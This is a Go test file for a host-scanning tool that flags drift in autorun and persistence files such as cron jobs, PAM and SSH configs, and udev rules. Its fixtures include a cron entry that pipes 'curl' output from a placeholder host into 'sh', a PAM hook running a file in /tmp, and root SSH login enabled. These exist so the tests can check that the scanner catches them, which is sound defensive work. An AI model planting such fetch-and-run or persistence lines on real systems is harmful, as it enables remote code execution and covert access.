package scan

import (
	"errors"
	"slices"
	"strings"
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/collect"
)

func autorun(path, hash string, lines ...string) collect.WatchedFile {
	return collect.WatchedFile{Path: path, SHA256: strings.Repeat(hash, 64), Size: 1, Owner: "root", Mode: "644", Lines: lines}
}

func stockAutorun() []collect.WatchedFile {
	return []collect.WatchedFile{
		autorun("/etc/pam.d/common-session", "a", "session required pam_unix.so"),
		autorun("/etc/ssh/sshd_config", "a", "UsePAM yes"),
		autorun("/etc/cron.daily/dpkg", "a", "/usr/libexec/dpkg/dpkg-db-backup"),
	}
}

func autorunFound(r *Result) []string {
	var out []string
	for _, f := range r.Findings {
		out = append(out, f.CheckID+" "+string(f.Severity)+" "+f.Evidence["path"])
	}
	slices.Sort(out)
	return out
}

func TestAutorunDrift(t *testing.T) {
	st := openStore(t)
	f := cleanFacts()
	// What the facts without these files leave to review.
	pending := scanWith(t, openStore(t), Meta{}, f).Baseline.Pending
	f.Files = append(f.Files, stockAutorun()...)
	if r := scanWith(t, st, Meta{}, f); len(r.Findings) != 0 || r.Baseline.Pending != pending {
		t.Fatalf("first scan: %v %+v", autorunFound(r), r.Baseline)
	}
	f.Files[len(f.Files)-2] = autorun("/etc/ssh/sshd_config", "b", "UsePAM yes", "PermitRootLogin yes")
	f.Files = append(f.Files, autorun("/etc/udev/rules.d/a.rules", "a", `RUN+="/bin/true"`))
	want := []string{"S7 high /etc/ssh/sshd_config", "S7 medium /etc/udev/rules.d/a.rules"}
	if r := scanWith(t, st, Meta{}, f); !slices.Equal(autorunFound(r), want) {
		t.Errorf("findings = %v, want %v", autorunFound(r), want)
	}
}

// A host scanned before these files were collected gets no flood, only what
// is plainly risky.
func TestUpgradeToAutorunFiles(t *testing.T) {
	st := openStore(t)
	savedByAnEarlierVersion(t, st, cleanFacts())
	f := cleanFacts()
	f.Host.Root = true
	f.Files = append(f.Files, stockAutorun()...)
	f.Files = append(f.Files,
		autorun("/etc/ssh/sshd_config.d/a.conf", "a", "PermitRootLogin yes"),
		autorun("/var/spool/cron/atjobs/a1", "a", "/usr/bin/true"),
		autorun("/etc/pam.d/x", "a", "session optional pam_exec.so /tmp/x"),
		autorun("/etc/cron.hourly/x", "a", "curl http://example.invalid | sh"))
	want := []string{"S1 high /etc/cron.hourly/x", "S7 high /etc/pam.d/x"}
	r := scanWith(t, st, Meta{}, f)
	if !slices.Equal(autorunFound(r), want) {
		t.Fatalf("findings = %v, want %v", autorunFound(r), want)
	}
	for _, x := range r.Findings {
		if x.BaselineStatus != "suspicious" || !strings.HasPrefix(x.Title, "Found on the first look here") {
			t.Errorf("%+v", x)
		}
	}
	// After the first look, a new file is new.
	f.Files = append(f.Files, autorun("/etc/update-motd.d/99", "a", "true"))
	if r := scanWith(t, st, Meta{}, f); !slices.Contains(autorunFound(r), "S7 medium /etc/update-motd.d/99") {
		t.Errorf("findings = %v", autorunFound(r))
	}
}

// A scan that could not read these files neither forgets them nor, later,
// reports them as new. The startup files are another collector's.
func TestAutorunCollectorFailed(t *testing.T) {
	st := openStore(t)
	f := cleanFacts()
	f.Files = append(f.Files, stockAutorun()...)
	scanWith(t, st, Meta{}, f)
	r := scanWith(t, st, Meta{}, cleanFacts(), errors.New("autorun: failed"))
	if len(r.Removed) != 0 {
		t.Errorf("removed %+v", r.Removed)
	}
	if r := scanWith(t, st, Meta{}, f); len(r.Findings) != 0 {
		t.Errorf("findings = %v", autorunFound(r))
	}
	// The first scan fails for them: the next one is their first look.
	st = openStore(t)
	scanWith(t, st, Meta{}, cleanFacts(), errors.New("autorun: failed"))
	if r := scanWith(t, st, Meta{}, f); len(r.Findings) != 0 {
		t.Errorf("after a failed first look: %v", autorunFound(r))
	}
}
